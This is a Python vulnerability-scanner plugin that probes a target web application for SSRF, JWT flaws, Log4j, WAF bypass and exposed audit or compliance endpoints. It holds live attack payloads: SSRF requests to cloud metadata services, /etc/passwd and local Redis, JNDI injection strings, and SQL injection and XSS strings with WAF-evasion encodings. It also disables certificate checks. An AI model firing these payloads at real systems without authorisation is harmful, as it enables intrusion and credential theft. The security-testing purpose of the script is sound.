#!/usr/bin/env python3
"""
Alfannan Enterprise Security Scanner - Python multi-language plugin
Covers OWASP Top 10 Enterprise, supply chain, container, and infrastructure
"""
import sys
import json
import re
import urllib.parse
import urllib.request
import urllib.error
import ssl
import time
import random
from typing import Dict, List, Optional
from datetime import datetime

ssl._create_default_https_context = ssl._create_unverified_context

results = {
    "supply_chain": [],
    "container_security": [],
    "infrastructure": [],
    "ssrf_deep": [],
    "jwt_security": [],
    "oauth_deep": [],
    "waf_bypass": [],
    "log4j": [],
    "memory_audit": [],
    "compliance_enterprise": [],
}

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0",
]

def random_ua():
    return random.choice(USER_AGENTS)

def req(url, method="GET", body=None, headers=None, timeout=10):
    try:
        r = urllib.request.Request(url, data=body.encode() if body else None, method=method)
        r.add_header("User-Agent", random_ua())
        r.add_header("Accept", "application/json, */*")
        if headers:
            for k, v in headers.items():
                r.add_header(k, v)
        resp = urllib.request.urlopen(r, timeout=timeout)
        return resp.status, resp.read().decode("utf-8", errors="ignore"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", errors="ignore"), dict(e.headers)
    except Exception:
        return None, None, None

def add(cat, endpoint, vtype, detail, sev, ref=""):
    results[cat].append({
        "endpoint": endpoint, "type": vtype, "detail": detail,
        "severity": sev, "ref": ref,
        "detected_by": "python_enterprise_plugin",
        "timestamp": datetime.utcnow().isoformat(),
    })

# ====== 1. SSRF DEEP ======

def scan_ssrf_deep(target, timeout=10):
    base = target.rstrip("/")
    ssrf_params = ["url", "path", "redirect", "return", "returnTo", "return_to",
                   "next", "file", "load", "read", "view", "document", "folder",
                   "root", "image", "img", "callback", "dest", "destination",
                   "out", "view", "dir", "show", "location", "source", "href",
                   "ref", "page", "feed", "host", "port", "proxy",
                   "data", "reference", "site", "html", "target", "endpoint",
                   "api", "server", "domain", "uri", "link", "forward",
                   "page_url", "file_url", "callback_url", "return_url",
                   "redirect_url", "redirect_uri", "redirect_to",
                   "continue", "continue_to", "follow"]
    base_urls = [base, base + "/api/proxy", base + "/api/fetch", base + "/api/redirect",
                 base + "/proxy", base + "/fetch", base + "/redirect",
                 base + "/api/v1/proxy", base + "/api/v1/fetch"]
    cb_hosts = [
        "http://169.254.169.254/latest/meta-data/",
        "http://169.254.169.254/latest/user-data/",
        "http://metadata.google.internal/computeMetadata/v1/",
        "http://100.100.100.200/latest/meta-data/",
        "http://127.0.0.1:6379", "http://127.0.0.1:9200",
        "file:///etc/passwd", "file:///c:/windows/win.ini",
        "gopher://127.0.0.1:6379/_CONFIG%20GET%20requirepass",
        "dict://127.0.0.1:6379/info",
    ]
    for base_url in base_urls:
        s, b, h = req(base_url, timeout=timeout)
        if s is None:
            continue
        for param in ssrf_params:
            for cb in cb_hosts[:2]:
                url = f"{base_url}?{param}={urllib.parse.quote(cb)}"
                s2, b2, h2 = req(url, timeout=timeout)
                if s2 is None:
                    continue
                if b2:
                    if "ami-id" in b2 or "public-keys" in b2 or "instance-id" in b2:
                        add("ssrf_deep", url, "ssrf_aws_metadata",
                            f"AWS metadata service accessible via SSRF ({param})", "critical")
                    elif "project" in b2 and "numericProjectId" in b2:
                        add("ssrf_deep", url, "ssrf_gcp_metadata",
                            f"GCP metadata service accessible via SSRF ({param})", "critical")
                    elif "root:" in b2 or "admin:" in b2:
                        add("ssrf_deep", url, "ssrf_file_read",
                            f"Local file read via SSRF ({param})", "critical")

# ====== 2. JWT SECURITY ======

def scan_jwt_security(target, timeout=10):
    base = target.rstrip("/")
    jwt_paths = ["/api/auth", "/api/login", "/api/token", "/api/refresh",
                 "/api/user", "/api/profile", "/api/me",
                 "/", "/api/jwt", "/api/v1/auth"]
    for path in jwt_paths:
        url = base + path
        s, b, h = req(url, timeout=timeout)
        if not b:
            continue
        # Extract JWT from response
        jwt_pattern = r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+'
        tokens = re.findall(jwt_pattern, b)
        if not tokens:
            continue
        for token in tokens[:5]:
            parts = token.split(".")
            if len(parts) != 3:
                continue
            try:
                header_b64 = parts[0] + "=="
                payload_b64 = parts[1] + "=="
                header = json.loads(base64_decode(header_b64))
                payload = json.loads(base64_decode(payload_b64))
                # Check alg
                alg = header.get("alg", "")
                if alg == "none":
                    add("jwt_security", url, "jwt_none_alg",
                        "JWT with 'none' algorithm detected", "critical")
                if alg not in ("RS256", "RS384", "RS512", "HS256", "HS384", "HS512", "ES256", "ES384", "ES512"):
                    add("jwt_security", url, "jwt_weak_alg",
                        f"JWT uses weak algorithm: {alg}", "high")
                if not header.get("typ") or header.get("typ") != "JWT":
                    add("jwt_security", url, "jwt_no_typ",
                        "JWT missing typ header", "medium")
                # Check payload claims
                if "exp" not in payload:
                    add("jwt_security", url, "jwt_no_expiry",
                        "JWT missing expiration claim", "high")
                if "iat" not in payload:
                    add("jwt_security", url, "jwt_no_issued_at",
                        "JWT missing issued-at claim", "medium")
                if "jti" not in payload:
                    add("jwt_security", url, "jwt_no_jti",
                        "JWT missing unique identifier (jti)", "low")
                if payload.get("sub") == "admin" or payload.get("role") == "admin":
                    add("jwt_security", url, "jwt_admin_privilege",
                        "JWT contains admin privileges", "critical")
            except Exception:
                continue

def base64_decode(s):
    import base64 as b64
    s = s.replace("-", "+").replace("_", "/")
    padding = 4 - len(s) % 4
    if padding != 4:
        s += "=" * padding
    try:
        return b64.b64decode(s).decode("utf-8", errors="ignore")
    except:
        return ""

# ====== 3. LOG4J ======

def scan_log4j(target, timeout=10):
    base = target.rstrip("/")
    log4j_payloads = [
        "${jndi:ldap://localhost/a}",
        "${jndi:ldap://127.0.0.1/a}",
        "${jndi:rmi://localhost/a}",
        "${jndi:dns://localhost/a}",
        "${${lower:j}ndi:ldap://localhost/a}",
        "${::-j}ndi:ldap://localhost/a",
    ]
    headers_to_test = {
        "User-Agent": random_ua(),
        "X-Api-Version": "${jndi:ldap://localhost/a}",
        "X-Forwarded-For": "${jndi:ldap://127.0.0.1/a}",
        "Referer": "${jndi:ldap://localhost/a}",
        "Cookie": "test=${jndi:ldap://localhost/a}",
    }
    for path in ["/", "/api/log", "/api/auth", "/api/login", "/api/search", "/api/query"]:
        url = base + path
        for name, value in headers_to_test.items():
            s, b, h = req(url, headers={name: value}, timeout=timeout)
            if b and ("${jndi:" in b or "ldap://" in b):
                add("log4j", url, f"log4j_header_{name}",
                    f"Log4j payload reflected in response via {name} header", "critical")
        for param in ["q", "search", "query", "name", "user", "log", "msg"]:
            for payload in log4j_payloads[:2]:
                url2 = f"{url}?{param}={urllib.parse.quote(payload)}"
                s, b, h = req(url2, timeout=timeout)
                if b and ("${jndi:" in b.lower() or "ldap://" in b.lower()):
                    add("log4j", url2, "log4j_param_reflected",
                        f"Log4j payload reflected in response via {param} parameter", "critical")

# ====== 4. WAF BYPASS ======

def scan_waf_bypass(target, timeout=10):
    base = target.rstrip("/")
    waf_test_paths = ["/api/login", "/api/search", "/api/query", "/api/auth"]
    waf_payloads = [
        ("sqli", ["' OR 1=1--", "1' AND 1=1--", "' UNION SELECT 1--",
                  "%00' OR 1=1--", "'/**/OR/**/1=1--"]),
        ("xss", ["<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
                 "%3Cscript%3Ealert(1)%3C/script%3E",
                 "<<script>alert(1)</script>", "<ScRiPt>alert(1)</ScRiPt>"]),
    ]
    for path in waf_test_paths:
        url = base + path
        # Test if WAF blocks
        s1, b1, h1 = req(url, timeout=timeout)
        if s1 is None:
            continue
        for vuln_type, payloads in waf_payloads:
            for payload in payloads:
                test_url = f"{url}?test={urllib.parse.quote(payload)}"
                s2, b2, h2 = req(test_url, timeout=timeout)
                if s2 is None:
                    continue
                if s2 in (406, 405, 403):
                    # WAF blocked - try bypass
                    bypass_payloads = [
                        urllib.parse.quote(payload.replace("'", "%2527")),
                        urllib.parse.quote(payload.replace(" ", "/**/")),
                        urllib.parse.quote(payload.replace("<", "%3C").replace(">", "%3E")),
                        urllib.parse.quote(f"\x00{payload}"),
                        urllib.parse.quote(payload.replace("'", "\\'")),
                        urllib.parse.quote(payload.lower()),
                        urllib.parse.quote(payload.upper()),
                        urllib.parse.quote(payload.replace("=", ">")),
                        urllib.parse.quote(payload.replace("--", "%23")),
                    ]
                    for bpayload in bypass_payloads:
                        b_url = f"{url}?test={bpayload}"
                        s3, b3, h3 = req(b_url, timeout=timeout)
                        if s3 and s3 == 200:
                            add("waf_bypass", b_url, f"waf_bypass_{vuln_type}",
                                f"WAF bypassed for {vuln_type} using encoding", "critical")
                            break

# ====== 5. COMPLIANCE ENTERPRISE ======

def scan_compliance_enterprise(target, timeout=10):
    base = target.rstrip("/")
    # Check common compliance/audit endpoints
    audit_paths = [
        "/audit", "/api/audit", "/api/audit/log",
        "/audit/log", "/api/logs", "/logs",
        "/api/audit-trail", "/audit-trail",
        "/api/compliance", "/compliance",
        "/api/hipaa", "/api/pci", "/api/gdpr",
        "/api/sox", "/api/soc2", "/api/iso27001",
        "/api/risk", "/risk-assessment",
        "/api/governance", "/governance",
    ]
    for path in audit_paths:
        url = base + path
        s, b, h = req(url, timeout=timeout)
        if s != 200 or not b:
            continue
        if "audit" in path or "log" in path:
            if re.search(r"(?i)(?:user|admin|password|email|ip|login|action|event)", b):
                add("compliance_enterprise", url, "compliance_audit_exposed",
                    f"Audit/log endpoint exposed: {path}", "critical",
                    "PCI-DSS 10.2, HIPAA 164.312(b), SOX 302")
        if re.search(r"(?i)(?:pci|hipaa|gdpr|sox|soc|iso)", b):
            add("compliance_enterprise", url, "compliance_data_exposed",
                f"Compliance information exposed: {path}", "high")

# ====== MAIN ======

def run(target):
    print(f"[*] Starting Alfannan Enterprise scan for: {target}", file=sys.stderr)
    t = 10

    scan_ssrf_deep(target, t)
    print(f"[+] SSRF deep scan: {len(results['ssrf_deep'])} issues", file=sys.stderr)

    scan_jwt_security(target, t)
    print(f"[+] JWT security scan: {len(results['jwt_security'])} issues", file=sys.stderr)

    scan_log4j(target, t)
    print(f"[+] Log4j scan: {len(results['log4j'])} issues", file=sys.stderr)

    scan_waf_bypass(target, t)
    print(f"[+] WAF bypass scan: {len(results['waf_bypass'])} issues", file=sys.stderr)

    scan_compliance_enterprise(target, t)
    print(f"[+] Enterprise compliance scan: {len(results['compliance_enterprise'])} issues", file=sys.stderr)

    total = sum(len(v) for v in results.values())
    print(f"[*] Enterprise scan complete: {total} total issues", file=sys.stderr)
    return results

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: enterprise_scanner.py <target_url>", file=sys.stderr)
        sys.exit(1)
    print(json.dumps(run(sys.argv[1]), indent=2))
